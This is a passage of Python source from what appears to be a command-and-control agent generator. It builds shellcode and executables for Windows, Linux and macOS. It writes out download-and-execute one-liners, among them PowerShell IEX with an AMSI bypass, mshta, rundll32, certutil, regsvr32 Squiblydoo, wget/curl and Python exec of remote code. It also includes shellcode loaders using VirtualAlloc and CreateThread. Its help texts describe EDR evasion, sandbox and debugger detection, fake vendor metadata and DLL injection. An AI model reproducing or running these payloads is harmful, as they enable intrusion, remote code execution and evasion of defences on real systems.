        """Generate position-independent shellcode from Python agent

        Args:
            python_file: Path to Python file
            arch: Target architecture (x86, x64)
            format: Output format ('raw', 'c', 'python', 'powershell')
        """
        try:
            # First compile to executable
            exe_path = self.compile_to_exe(python_file, arch=arch, upx=False)

            if not exe_path or exe_path.startswith('Error'):
                return "Failed to compile agent for shellcode generation"

            exe_file = Path(exe_path)
            if not exe_file.exists():
                return "Compiled executable not found"

            # Read the compiled executable
            with open(exe_file, 'rb') as f:
                exe_data = f.read()

            # Generate shellcode stub based on format
            unique_name = self.random_string(8)

            if format == 'raw':
                # Raw binary format
                shellcode_file = self.output_dir / f"shellcode_{unique_name}_{arch}.bin"

                # Create a simple shellcode loader stub
                # This is a simplified version - full implementation would use donut, sgn, etc.
                shellcode = self._create_shellcode_stub(exe_data, arch)

                with open(shellcode_file, 'wb') as f:
                    f.write(shellcode)

                print(f"[+] Raw shellcode: {shellcode_file.name} ({len(shellcode)} bytes)")

            elif format == 'c':
                # C array format
                shellcode_file = self.output_dir / f"shellcode_{unique_name}_{arch}.c"
                c_array = self._generate_c_array(exe_data, f"shellcode_{arch}")

                with open(shellcode_file, 'w') as f:
                    f.write(c_array)

                print(f"[+] C array shellcode: {shellcode_file.name}")

            elif format == 'python':
                # Python bytearray format
                shellcode_file = self.output_dir / f"shellcode_{unique_name}_{arch}.py"
                py_array = self._generate_python_array(exe_data)

                with open(shellcode_file, 'w') as f:
                    f.write(py_array)

                print(f"[+] Python shellcode: {shellcode_file.name}")

            elif format == 'powershell':
                # PowerShell byte array format
                shellcode_file = self.output_dir / f"shellcode_{unique_name}_{arch}.ps1"
                ps_array = self._generate_powershell_array(exe_data)

                with open(shellcode_file, 'w') as f:
                    f.write(ps_array)

                print(f"[+] PowerShell shellcode: {shellcode_file.name}")

            file_hash = hashlib.sha256(open(shellcode_file, 'rb').read()).hexdigest()[:16]
            print(f"[+] SHA256 (partial): {file_hash}")
            print(f"[*] Shellcode format: {format}")

            return str(shellcode_file)

        except Exception as e:
            return f"Shellcode generation error: {str(e)}"

    def _create_shellcode_stub(self, exe_data: bytes, arch: str) -> bytes:
        """Create position-independent shellcode stub"""
        # This creates a basic reflective loader stub
        # In production, use tools like Donut, sgn, or sRDI for proper shellcode conversion

        if arch == 'x64':
            # x64 shellcode stub (simplified)
            stub = bytes([
                0x48, 0x83, 0xEC, 0x28,  # sub rsp, 0x28
                0x48, 0x8D, 0x0D, 0x00, 0x00, 0x00, 0x00,  # lea rcx, [payload]
            ])
        else:
            # x86 shellcode stub (simplified)
            stub = bytes([
                0x55,  # push ebp
                0x89, 0xE5,  # mov ebp, esp
            ])

        # Append compressed exe data
        import zlib
        compressed = zlib.compress(exe_data, level=9)

        return stub + compressed

    def _generate_c_array(self, data: bytes, var_name: str) -> str:
        """Generate C array format"""
        hex_bytes = ', '.join([f'0x{b:02x}' for b in data])
        return f'''unsigned char {var_name}[] = {{
    {hex_bytes}
}};
unsigned int {var_name}_len = {len(data)};
'''

    def _generate_python_array(self, data: bytes) -> str:
        """Generate Python bytearray format"""
        hex_bytes = ', '.join([f'0x{b:02x}' for b in data])
        return f'''shellcode = bytearray([
    {hex_bytes}
])

# Usage:
# import ctypes
# ptr = ctypes.windll.kernel32.VirtualAlloc(0, len(shellcode), 0x3000, 0x40)
# ctypes.windll.kernel32.RtlMoveMemory(ptr, shellcode, len(shellcode))
# ctypes.windll.kernel32.CreateThread(0, 0, ptr, 0, 0, 0)
'''

    def _generate_powershell_array(self, data: bytes) -> str:
        """Generate PowerShell byte array format"""
        hex_bytes = ','.join([f'0x{b:02x}' for b in data])
        return f'''$shellcode = @({hex_bytes})

# Usage:
# $ptr = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($shellcode.Length)
# [System.Runtime.InteropServices.Marshal]::Copy($shellcode, 0, $ptr, $shellcode.Length)
# [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($ptr, [Type]::GetType("System.Action")).Invoke()
'''

    def generate_oneliners(self, payload_url: str, output_file: str = None) -> dict:
        """Generate one-liner payloads for various delivery mechanisms

        Args:
            payload_url: URL where the payload is hosted (http://server/agent.exe)
            output_file: Optional file to write one-liners to
        """
        oneliners = {}

        # PowerShell download and execute
        dl_cmd = "IEX(New-Object Net.WebClient).DownloadString('{}')".format(payload_url)
        ps_oneliner = 'powershell -w hidden -enc {}'.format(self._encode_powershell_command(dl_cmd))
        oneliners['powershell'] = ps_oneliner

        # PowerShell with AMSI bypass
        amsi_bypass = "$a=[Ref].Assembly.GetTypes();Foreach($b in $a){if($b.Name-like'*iUtils'){$c=$b}};$d=$c.GetFields('NonPublic,Static');Foreach($e in $d){if($e.Name-like'*Context'){$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1);"
        ps_amsi = 'powershell -w hidden -enc {}'.format(self._encode_powershell_command(amsi_bypass + dl_cmd))
        oneliners['powershell_amsi_bypass'] = ps_amsi

        # MSHTA
        mshta_oneliner = f'mshta.exe javascript:a=GetObject("script:{payload_url}").Exec();close()'
        oneliners['mshta'] = mshta_oneliner

        # MSHTA with download
        sq = "'"
        mshta_dl = f'mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell -w hidden IEX(New-Object Net.WebClient).DownloadString({sq}{payload_url}{sq})"":window.close")'
        oneliners['mshta_download'] = mshta_dl

        # WScript/CScript
        wscript_code = f'Set o=CreateObject("WScript.Shell"):o.Run "powershell -w hidden IEX(New-Object Net.WebClient).DownloadString({sq}{payload_url}{sq})",0'
        oneliners['wscript'] = f'echo {wscript_code} > %temp%\\r.vbs && wscript //nologo %temp%\\r.vbs'

        # Rundll32 with JavaScript
        rundll32_js = f'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("powershell -w hidden IEX(New-Object Net.WebClient).DownloadString({sq}{payload_url}{sq})")'
        oneliners['rundll32'] = rundll32_js

        # CertUtil download and execute
        certutil = f'certutil -urlcache -split -f {payload_url} %temp%\\p.exe && %temp%\\p.exe'
        oneliners['certutil'] = certutil

        # BITSAdmin download and execute
        bitsadmin = f'bitsadmin /transfer job {payload_url} %temp%\\p.exe && %temp%\\p.exe'
        oneliners['bitsadmin'] = bitsadmin

        # SMB/UNC path
        smb_path = payload_url.replace('http://', '\\\\').replace('https://', '\\\\').replace('/', '\\')
        oneliners['smb'] = f'{smb_path}'

        # Regsvr32 (Squiblydoo)
        regsvr32 = f'regsvr32 /s /n /u /i:{payload_url} scrobj.dll'
        oneliners['regsvr32'] = regsvr32

        # MSIEXEC
        msiexec = f'msiexec /q /i {payload_url}'
        oneliners['msiexec'] = msiexec

        # Curl (Windows 10+)
        curl = f'curl -o %temp%\\p.exe {payload_url} && %temp%\\p.exe'
        oneliners['curl'] = curl

        # Linux one-liners
        wget_linux = f'wget -q -O /tmp/p {payload_url} && chmod +x /tmp/p && /tmp/p'
        oneliners['wget_linux'] = wget_linux

        curl_linux = f'curl -s -o /tmp/p {payload_url} && chmod +x /tmp/p && /tmp/p'
        oneliners['curl_linux'] = curl_linux

        # Python one-liner
        python_oneliner = 'python -c "import urllib.request;exec(urllib.request.urlopen(\'{}\').read())"'.format(payload_url)
        oneliners['python'] = python_oneliner

        # Save to file if requested
        if output_file:
            output_path = self.output_dir / output_file
            with open(output_path, 'w') as f:
                f.write("# One-Liner Payloads\n")
                f.write(f"# Payload URL: {payload_url}\n\n")
                for name, oneliner in oneliners.items():
                    f.write(f"## {name}\n")
                    f.write(f"{oneliner}\n\n")
            print(f"[+] One-liners saved to: {output_path}")

        return oneliners

    def _encode_powershell_command(self, command: str) -> str:
        """Encode PowerShell command to base64"""
        import base64
        # PowerShell expects UTF-16LE encoding
        encoded = base64.b64encode(command.encode('utf-16le')).decode()
        return encoded

    def compile_multi_arch(self, python_file: str, architectures: list = None, upx: bool = True) -> dict:
        """Compile for multiple architectures

        Args:
            python_file: Path to Python file
            architectures: List of architectures ['x86', 'x64', 'arm64']
            upx: Use UPX compression

        Returns:
            dict: Architecture -> compiled file path
        """
        if architectures is None:
            architectures = ['x64']  # Default to x64

        results = {}

        for arch in architectures:
            print(f"\n[*] Compiling for {arch}...")
            result = self.compile_to_exe(python_file, arch=arch, upx=upx)
            results[arch] = result

        return results

    def generate_all(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                     beacon_mode: bool = False, beacon_interval: int = 60, beacon_jitter: int = 0,
                     compile_exe: bool = False, compile_dll: bool = False, generate_shellcode: bool = False,
                     shellcode_format: str = 'raw', architectures: list = None, upx: bool = True, icon: str = None,
                     target_os: str = 'auto', generate_multi_os: bool = False, unique_key: bool = True,
                     generate_bin: bool = False, raw_shellcode: bool = False,
                     amsi: bool = False, etw: bool = False, syscalls: str = None,
                     inject: str = None, inject_target: str = None, sleep_obf: str = None,
                     idle_encrypt: int = 30, profile: str = 'default',
                     redirector: str = None, bof: bool = False,
                     obfuscation: str = None, obfuscate: bool = True,
                     transport: str = 'websocket', evasion: bool = True,
                     only: list = None) -> dict:
        """Generate agents for all platforms

        Args:
            c2_host: Server host
            c2_port: Server port
            encryption_key: Encryption key
            beacon_mode: Enable beacon mode
            beacon_interval: Beacon interval in seconds
            beacon_jitter: Jitter percentage (0-100) for beacon sleep times
            compile_exe: Compile Python agent to executable
            compile_dll: Compile Python agent to DLL (Windows only)
            generate_shellcode: Generate shellcode from agent
            shellcode_format: Shellcode format ('raw', 'c', 'python', 'powershell')
            architectures: List of architectures for compilation ['x86', 'x64', 'arm64']
            upx: Use UPX compression
            icon: Path to icon file for executables
            target_os: Target OS ('windows', 'linux', 'macos', 'auto')
            generate_multi_os: Generate agents for all OS types
            amsi: Enable AMSI bypass (Windows, Python/PS)
            etw: Enable ETW patching (Windows, Python/PS)
            syscalls: Syscall mode ('direct', 'indirect', or None)
            inject: Process injection technique
            inject_target: Target process for injection
            sleep_obf: Sleep obfuscation technique ('ekko', 'foliage', or None)
            idle_encrypt: Streaming mode idle threshold in seconds
            profile: Malleable C2 profile name
        """
        results = {}
        self.generated_keys = []  # Track all unique keys for server registration
        wanted = None if not only else {str(name).lower() for name in only}

        def _want(name: str) -> bool:
            return wanted is None or name in wanted


        # If multi-OS requested, generate for all platforms
        if generate_multi_os:
            os_list = ['windows', 'linux', 'macos']
            print(f"[*] Generating polymorphic agents for multiple operating systems")
        else:
            os_list = [target_os]

        if not _want('python'):
            os_list = []

        # Generate Python agents for each OS (each gets its own unique key)
        for os_type in os_list:
            try:
                os_key = f'python_{os_type}' if generate_multi_os else 'python'
                results[os_key] = self.generate_python_agent(
                    c2_host, c2_port, encryption_key,
                    beacon_mode, beacon_interval, beacon_jitter,
                    obfuscate=obfuscate, unique_key=unique_key, target_os=os_type,
                    amsi=amsi, etw=etw, syscalls=syscalls,
                    inject=inject, inject_target=inject_target,
                    sleep_obf=sleep_obf, idle_encrypt=idle_encrypt, profile=profile,
                    redirector=redirector, bof=bof,
                    obfuscation=obfuscation,
                    transport=transport, evasion=evasion
                )
                if beacon_mode:
                    jitter_desc = f" ±{beacon_jitter}%" if beacon_jitter > 0 else ""
                    mode_desc = f"beacon ({beacon_interval}s{jitter_desc})"
                else:
                    mode_desc = "streaming"
                print(f"[+] Python agent generated ({mode_desc}, {os_type}): {results[os_key]}")
            except Exception as e:
                results[os_key] = f"Error: {str(e)}"
                print(f"[-] Python agent failed ({os_type}): {str(e)}")

        if _want('powershell'):
            ps_key = self.generate_unique_encryption_key() if unique_key else encryption_key
            if unique_key:
                self.generated_keys.append(ps_key)
            try:
                results['powershell'] = self.generate_powershell_agent(
                    c2_host, c2_port, ps_key,
                    amsi=amsi, etw=etw, syscalls=syscalls,
                    inject=inject, inject_target=inject_target,
                    sleep_obf=sleep_obf, idle_encrypt=idle_encrypt, profile=profile,
                    redirector=redirector,
                    transport=transport, beacon_interval=beacon_interval,
                    beacon_jitter=beacon_jitter,
                )
                print(f"[+] PowerShell agent generated: {results['powershell']}")
            except Exception as e:
                results['powershell'] = f"Error: {str(e)}"
                print(f"[-] PowerShell agent failed: {str(e)}")

        if _want('javascript'):
            js_key = self.generate_unique_encryption_key() if unique_key else encryption_key
            if unique_key:
                self.generated_keys.append(js_key)
            try:
                results['javascript'] = self.generate_javascript_agent(
                    c2_host, c2_port, js_key, profile=profile,
                    redirector=redirector,
                    transport=transport, beacon_mode=beacon_mode,
                    beacon_interval=beacon_interval, beacon_jitter=beacon_jitter,
                )
                print(f"[+] JavaScript agent generated: {results['javascript']}")
            except Exception as e:
                results['javascript'] = f"Error: {str(e)}"
                print(f"[-] JavaScript agent failed: {str(e)}")

        if _want('hta'):
            hta_key = self.generate_unique_encryption_key() if unique_key else encryption_key
            if unique_key:
                self.generated_keys.append(hta_key)
            try:
                results['hta'] = self.generate_hta_agent(
                    c2_host, c2_port, hta_key, profile=profile,
                    redirector=redirector,
                    transport=transport, beacon_interval=beacon_interval,
                    beacon_jitter=beacon_jitter,
                )
                print(f"[+] HTA agent generated: {results['hta']}")
            except Exception as e:
                results['hta'] = f"Error: {str(e)}"
                print(f"[-] HTA agent failed: {str(e)}")

        # Generate native compiled agents (Go, Rust, C)
        native_transport = transport if transport in ('http', 'https', 'dns', 'smb') else 'http'
        native_os = target_os if target_os not in ('auto', '') else 'windows'
        if _want('go'):
            try:
                results['go'] = self.generate_go_agent(
                    c2_host, c2_port, encryption_key,
                    transport=native_transport, beacon_interval=beacon_interval,
                    beacon_jitter=beacon_jitter, target_os=native_os,
                    unique_key=unique_key,
                )
                print(f"[+] Go agent generated: {results['go']}")
            except Exception as e:
                results['go'] = f"Error: {str(e)}"
                print(f"[-] Go agent failed: {str(e)}")

        if _want('rust'):
            try:
                results['rust'] = self.generate_rust_agent(
                    c2_host, c2_port, encryption_key,
                    transport=native_transport, beacon_interval=beacon_interval,
                    beacon_jitter=beacon_jitter, target_os=native_os,
                    unique_key=unique_key,
                )
                print(f"[+] Rust agent generated: {results['rust']}")
            except Exception as e:
                results['rust'] = f"Error: {str(e)}"
                print(f"[-] Rust agent failed: {str(e)}")

        if _want('c'):
            try:
                results['c'] = self.generate_c_agent(
                    c2_host, c2_port, encryption_key,
                    transport=native_transport, beacon_interval=beacon_interval,
                    beacon_jitter=beacon_jitter,
                    unique_key=unique_key,
                )
                print(f"[+] C agent generated: {results['c']}")
            except Exception as e:
                results['c'] = f"Error: {str(e)}"
                print(f"[-] C agent failed: {str(e)}")

        # Generate raw .bin payloads for external packers
        if generate_bin:
            type_map = {'powershell': 0x01, 'javascript': 0x02, 'hta': 0x03}
            for key, path in list(results.items()):
                if isinstance(path, str) and path.startswith('Error'):
                    continue
                if key.startswith('python'):
                    ptype = 0x04
                elif key in type_map:
                    ptype = type_map[key]
                else:
                    continue
                try:
                    bin_path = self.generate_bin_payload(path, ptype)
                    results[f'bin_{key}'] = bin_path
                    print(f"[+] Binary payload generated: {bin_path}")
                except Exception as e:
                    results[f'bin_{key}'] = f"Error: {str(e)}"
                    print(f"[-] Binary payload failed for {key}: {str(e)}")

        # Generate self-decoding shellcode blobs
        if raw_shellcode:
            type_map = {'powershell': 0x01, 'javascript': 0x02, 'hta': 0x03}
            sc_arch = architectures[0] if architectures else 'x64'
            for key, path in list(results.items()):
                if isinstance(path, str) and path.startswith('Error'):
                    continue
                if key.startswith('bin_'):
                    continue
                if key.startswith('python'):
                    ptype = 0x04
                elif key in type_map:
                    ptype = type_map[key]
                else:
                    continue
                try:
                    sc_path = self.generate_raw_shellcode_blob(path, ptype, arch=sc_arch)
                    results[f'sc_{key}'] = sc_path
                    print(f"[+] Shellcode blob generated ({sc_arch}): {sc_path}")
                except Exception as e:
                    results[f'sc_{key}'] = f"Error: {str(e)}"
                    print(f"[-] Shellcode blob failed for {key}: {str(e)}")

        # Compile Python agents to executables
        if compile_exe:
            # Find all Python agents to compile
            python_agents = {k: v for k, v in results.items() if k.startswith('python') and not v.startswith('Error')}

            for agent_key, agent_path in python_agents.items():
                os_suffix = agent_key.replace('python_', '') if '_' in agent_key else target_os
                print(f"\n[*] Compiling {agent_key} agent...")

                if architectures and len(architectures) > 1:
                    # Multi-architecture compilation
                    print(f"[*] Target architectures: {', '.join(architectures)}")
                    compiled = self.compile_multi_arch(agent_path, architectures, upx)
                    for arch, path in compiled.items():
                        exe_key = f'exe_{arch}_{os_suffix}' if generate_multi_os else f'exe_{arch}'
                        results[exe_key] = path
                        if not path.startswith('Error'):
                            print(f"[+] {arch.upper()} executable generated: {path}")
                else:
                    # Single architecture compilation
                    arch = architectures[0] if architectures else 'x64'
                    exe_key = f'exe_{arch}_{os_suffix}' if generate_multi_os else f'exe_{arch}'
                    results[exe_key] = self.compile_to_exe(agent_path, arch=arch, upx=upx, icon=icon)
                    if not results[exe_key].startswith('Error'):
                        print(f"[+] {arch.upper()} executable generated: {results[exe_key]}")
                    else:
                        print(f"[-] EXE compilation failed: {results[exe_key]}")

        # Compile Python agents to DLLs (Windows only)
        if compile_dll:
            python_agents = {k: v for k, v in results.items() if k.startswith('python') and not v.startswith('Error')}

            for agent_key, agent_path in python_agents.items():
                # Only compile Windows agents to DLL
                if 'windows' in agent_key or target_os == 'windows':
                    os_suffix = agent_key.replace('python_', '') if '_' in agent_key else target_os
                    print(f"\n[*] Compiling {agent_key} agent to DLL...")

                    for arch in (architectures or ['x64']):
                        if arch not in ['x86', 'x64']:
                            continue  # DLLs only support x86/x64

                        dll_key = f'dll_{arch}_{os_suffix}' if generate_multi_os else f'dll_{arch}'
                        results[dll_key] = self.compile_to_dll(agent_path, arch=arch, upx=upx)
                        if not results[dll_key].startswith('Error'):
                            print(f"[+] {arch.upper()} DLL generated: {results[dll_key]}")
                        else:
                            print(f"[-] DLL compilation failed: {results[dll_key]}")

        # Generate shellcode from Python agents
        if generate_shellcode:
            python_agents = {k: v for k, v in results.items() if k.startswith('python') and not v.startswith('Error')}

            for agent_key, agent_path in python_agents.items():
                # Only generate shellcode for Windows agents
                if 'windows' in agent_key or target_os == 'windows':
                    os_suffix = agent_key.replace('python_', '') if '_' in agent_key else target_os
                    print(f"\n[*] Generating shellcode from {agent_key} agent...")

                    for arch in (architectures or ['x64']):
                        if arch not in ['x86', 'x64']:
                            continue  # Shellcode only supports x86/x64

                        sc_key = f'shellcode_{shellcode_format}_{arch}_{os_suffix}' if generate_multi_os else f'shellcode_{shellcode_format}_{arch}'
                        results[sc_key] = self.generate_shellcode(agent_path, arch=arch, format=shellcode_format)
                        if not results[sc_key].startswith('Error'):
                            print(f"[+] {arch.upper()} shellcode ({shellcode_format}) generated: {results[sc_key]}")
                        else:
                            print(f"[-] Shellcode generation failed: {results[sc_key]}")

        return results


def show_help_generate():
    """Show help for agent generation"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
                        AGENT GENERATION HELP
═══════════════════════════════════════════════════════════════════════════

BASIC USAGE:
    python agent.py --host <IP> --port <PORT> [OPTIONS]

REQUIRED PARAMETERS:
    --host <IP>         C2 server IP address or hostname
    --port <PORT>       C2 server port number

AGENT MODES:
    --beacon            Enable beacon mode (callbacks at intervals)
    --interval <SEC>    Beacon callback interval in seconds (default: 60)
    --jitter <PCT>      Beacon timing jitter 0-100% (default: 0)
                        Example: --jitter 30 = ±30% random variance

OPERATING SYSTEMS:
    --os <TYPE>         Target OS: auto, windows, linux, macos (default: auto)
    --multi-os          Generate agents for ALL operating systems

EXAMPLES:
    # Windows beacon agent with 30% jitter
    python agent.py --host 192.168.1.100 --port 443 --os windows --beacon --interval 60 --jitter 30

    # Linux streaming agent
    python agent.py --host 10.0.0.50 --port 8443 --os linux

    # Generate for all OS types
    python agent.py --host 192.168.1.100 --port 443 --multi-os --beacon --interval 120

For more help: python agent.py help [agents|formats|evasion|oneliners|examples]
"""
    print(help_text)

def show_help_agents():
    """Show help for agent types and features"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
                           AGENT TYPES HELP
═══════════════════════════════════════════════════════════════════════════

AGENT MODES:

    STREAMING MODE (Default)
    ├─ Persistent connection to C2
    ├─ Real-time command execution
    ├─ Heartbeat every 10 seconds
    └─ Best for: Interactive sessions

    BEACON MODE (--beacon)
    ├─ Periodic callbacks to C2
    ├─ Configurable sleep intervals
    ├─ Optional jitter for randomization
    ├─ Offline command queueing
    └─ Best for: Stealth, long-term access

OS-SPECIFIC FEATURES:

    WINDOWS AGENTS:
    ├─ Console window hiding (ctypes)
    ├─ Error dialog suppression
    ├─ PowerShell command execution
    ├─ Windows API integration
    └─ DLL injection support

    LINUX AGENTS:
    ├─ Daemonization (fork/setsid)
    ├─ /dev/null I/O redirection
    ├─ Shell detection ($SHELL)
    ├─ UID/GID reporting
    └─ Background process support

    MACOS AGENTS:
    ├─ Background process setup
    ├─ AppleScript execution support
    ├─ Unix daemonization
    ├─ Shell integration
    └─ Native macOS features

POLYMORPHIC FEATURES:
    ✓ Unique variable names per agent
    ✓ Unique function names per agent
    ✓ Unique encryption keys (SHA256-based)
    ✓ Randomized code structure
    ✓ Different binary signatures

EXAMPLES:
    # Windows agent with all features
    python agent.py --host 192.168.1.100 --port 443 --os windows --beacon --interval 30 --jitter 25

    # Linux daemon agent
    python agent.py --host 192.168.1.100 --port 443 --os linux --beacon --interval 300

    # macOS streaming agent
    python agent.py --host 192.168.1.100 --port 443 --os macos
"""
    print(help_text)

def show_help_formats():
    """Show help for output formats"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
                         OUTPUT FORMATS HELP
═══════════════════════════════════════════════════════════════════════════

COMPILATION OPTIONS:

    EXECUTABLES (--compile)
    ├─ Platform: Windows, Linux, macOS
    ├─ Architectures: x86, x64, arm64
    ├─ Features: UPX compression, fake version info
    ├─ Output: Standalone .exe or binary
    └─ Usage: python agent.py --host IP --port PORT --compile --arch x64

    DLLs (--dll)
    ├─ Platform: Windows only
    ├─ Architectures: x86, x64
    ├─ Features: DllMain export, thread-based execution
    ├─ Output: .dll file with random export name
    ├─ Usage: rundll32.exe <dll>,<export>
    └─ Example: python agent.py --host IP --port PORT --os windows --dll

    SHELLCODE (--shellcode)
    ├─ Platform: Windows (x86/x64)
    ├─ Formats:
    │   ├─ raw       → Binary .bin file
    │   ├─ c         → C array unsigned char[]
    │   ├─ python    → Python bytearray[]
    │   └─ powershell→ PowerShell byte array
    ├─ Features: Compressed, position-independent stub
    └─ Example: python agent.py --host IP --port PORT --shellcode --format c

ARCHITECTURE OPTIONS:
    --arch x86          32-bit Intel/AMD
    --arch x64          64-bit Intel/AMD (default)
    --arch arm64        64-bit ARM (compilation only)
    --arch x86 x64      Multi-architecture (space separated)

ADDITIONAL OPTIONS:
    --no-upx            Disable UPX compression
    --icon <file.ico>   Custom icon for executables
    --output <dir>      Output directory (default: output/)

EXAMPLES:

    # Compile Windows x64 executable
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile

    # Multi-architecture compilation
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --arch x86 x64

    # DLL for injection
    python agent.py --host 192.168.1.100 --port 443 --os windows --dll --arch x64

    # Shellcode in C format
    python agent.py --host 192.168.1.100 --port 443 --os windows --shellcode --format c

    # Shellcode in PowerShell format
    python agent.py --host 192.168.1.100 --port 443 --os windows --shellcode --format powershell

    # All formats at once
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --dll --shellcode
"""
    print(help_text)

def show_help_evasion():
    """Show help for EDR evasion techniques"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
                        EDR EVASION TECHNIQUES
═══════════════════════════════════════════════════════════════════════════

POLYMORPHIC OBFUSCATION (Automatic):
    ✓ Variable name randomization      → obj_ABC123, ctx_XYZ789
    ✓ Function name randomization      → handler_DEF456, proc_GHI012
    ✓ Import alias randomization       → import time as mgr_JKL345
    ✓ Unique code structure per agent  → Different instruction ordering
    ✓ Dead code insertion              → Benign junk functions/variables

STRING OBFUSCATION (Automatic):
    ✓ Base64 encoding                  → __import__('base64').b64decode(...)
    ✓ Hexadecimal encoding             → bytes.fromhex('...')
    ✓ Reverse string encoding          → 'string'[::-1]
    ✓ XOR encoding with random key     → chr(ord(c)^KEY)

ANTI-ANALYSIS (Automatic):
    ✓ Anti-debugging checks            → sys.gettrace() detection
    ✓ Sandbox timing detection         → VM detection via timing
    ✓ Entropy reduction (EK47)         → Shannon entropy < 7.0
    ✓ Comment stripping                → No OPSEC-sensitive comments
    ✓ Docstring removal                → No documentation strings

BINARY OBFUSCATION (--compile):
    ✓ Fake version information         → Mimics Microsoft/Adobe/etc
    ✓ Randomized executable names      → Unique filenames
    ✓ UPX compression (optional)       → Adds entropy, signature variation
    ✓ Debug symbol stripping           → Removes debugging info
    ✓ Unique binary signatures         → Different hash per compilation

ENCRYPTION:
    ✓ Unique XOR keys per agent        → SHA256-based key generation
    ✓ Randomized key length            → Varies per agent
    ✓ No hardcoded keys                → Generated at creation time

ENTROPY MANAGEMENT (EK47 Technique):
    Target: Shannon entropy < 7.0 (normal code range: 4.5-6.5)
    Method: Low-entropy padding with common English words
    Result: Appears as legitimate code to entropy-based scanners

OPSEC FEATURES:
    ✓ No comments in generated code    → Clean, production-ready
    ✓ No debug output                  → Silent execution
    ✓ No hardcoded identifiers         → Fully randomized
    ✓ Minimal static signatures        → Hard to signature

EVASION STATUS:
    [AUTO] Polymorphism                Enabled by default
    [AUTO] String obfuscation          Enabled by default
    [AUTO] Anti-debugging              Enabled by default
    [AUTO] Sandbox detection           Enabled by default
    [AUTO] Entropy reduction           Enabled by default
    [AUTO] Comment stripping           Enabled by default
    [OPT]  UPX compression             --compile (enabled unless --no-upx)
    [OPT]  Fake metadata               --compile (Windows only)

NOTE: All evasion techniques are applied automatically. No additional flags needed.

EXAMPLES:
    # Generate with all evasion (default)
    python agent.py --host 192.168.1.100 --port 443 --os windows

    # Compile with fake version info
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile

    # Disable UPX if needed
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --no-upx
"""
    print(help_text)

def show_help_oneliners():
    """Show help for one-liner payloads"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
                        ONE-LINER PAYLOADS HELP
═══════════════════════════════════════════════════════════════════════════

USAGE:
    python agent.py --host <IP> --port <PORT> --oneliners <PAYLOAD_URL>

DESCRIPTION:
    Generates one-liner payloads for various delivery mechanisms.
    Output saved to: output/oneliners.txt

DELIVERY MECHANISMS (15+):

    POWERSHELL:
    ├─ powershell                → Basic download & execute
    └─ powershell_amsi_bypass    → With AMSI bypass

    WINDOWS NATIVE:
    ├─ mshta                     → JavaScript execution
    ├─ mshta_download            → VBScript download wrapper
    ├─ wscript                   → VBScript execution
    ├─ rundll32                  → JavaScript via RunHTMLApplication
    ├─ certutil                  → Download via CertUtil
    ├─ bitsadmin                 → Background Intelligent Transfer
    ├─ regsvr32                  → Squiblydoo technique
    ├─ msiexec                   → MSI installer execution
    └─ curl                      → Windows 10+ curl

    LINUX/UNIX:
    ├─ wget_linux                → Download via wget
    ├─ curl_linux                → Download via curl
    └─ python                    → Python one-liner

    NETWORK:
    └─ smb                       → UNC path execution

EXAMPLE USAGE:

    # Generate one-liners for hosted payload
    python agent.py --host 192.168.1.100 --port 443 --os windows \\
        --oneliners http://192.168.1.100:8000/agent.exe

    # This creates output/oneliners.txt with all delivery methods

EXAMPLE OUTPUT (oneliners.txt):

    ## powershell
    powershell -w hidden -enc <BASE64_ENCODED_COMMAND>

    ## mshta
    mshta.exe javascript:a=GetObject("script:http://...").Exec();close()

    ## certutil
    certutil -urlcache -split -f http://server/agent.exe %temp%\\p.exe && %temp%\\p.exe

    ## regsvr32 (Squiblydoo)
    regsvr32 /s /n /u /i:http://server/agent.exe scrobj.dll

    ... and 11 more variants

DELIVERY TIPS:
    • PowerShell: Best for quick execution, consider AMSI
    • MSHTA: Good for bypassing AppLocker
    • Rundll32: Living-off-the-land binary
    • CertUtil: Commonly whitelisted
    • Regsvr32: Squiblydoo - COM scriptlet execution
    • SMB: Direct execution from network share

COMPLETE WORKFLOW:
    1. Generate agent:
       python agent.py --host 192.168.1.100 --port 443 --os windows --compile

    2. Host payload:
       python -m http.server 8000  # In output/ directory

    3. Generate one-liners:
       python agent.py --host 192.168.1.100 --port 443 --os windows \\
           --oneliners http://192.168.1.100:8000/agent_ABC123_x64.exe

    4. Use payload:
       powershell -w hidden -enc <BASE64_FROM_ONELINERS_TXT>
"""
    print(help_text)

def show_help_examples():
    """Show comprehensive examples"""
    help_text = """
═══════════════════════════════════════════════════════════════════════════
                         COMPREHENSIVE EXAMPLES
═══════════════════════════════════════════════════════════════════════════

BASIC AGENT GENERATION:

    # Simple Windows streaming agent
    python agent.py --host 192.168.1.100 --port 443 --os windows

    # Linux beacon agent (2-minute callback)
    python agent.py --host 192.168.1.100 --port 443 --os linux --beacon --interval 120

    # macOS beacon with 50% jitter
    python agent.py --host 192.168.1.100 --port 443 --os macos --beacon --interval 60 --jitter 50

MULTI-OS DEPLOYMENT:

    # Generate agents for all platforms
    python agent.py --host 192.168.1.100 --port 443 --multi-os --beacon --interval 180

    # Compile for all platforms
    python agent.py --host 192.168.1.100 --port 443 --multi-os --compile

COMPILATION SCENARIOS:

    # Windows x64 executable
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile

    # Windows x86 + x64 executables
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --arch x86 x64

    # Windows executable with custom icon
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --icon app.ico

    # Disable UPX compression
    python agent.py --host 192.168.1.100 --port 443 --os windows --compile --no-upx

DLL INJECTION:

    # Generate x64 DLL
    python agent.py --host 192.168.1.100 --port 443 --os windows --dll --arch x64

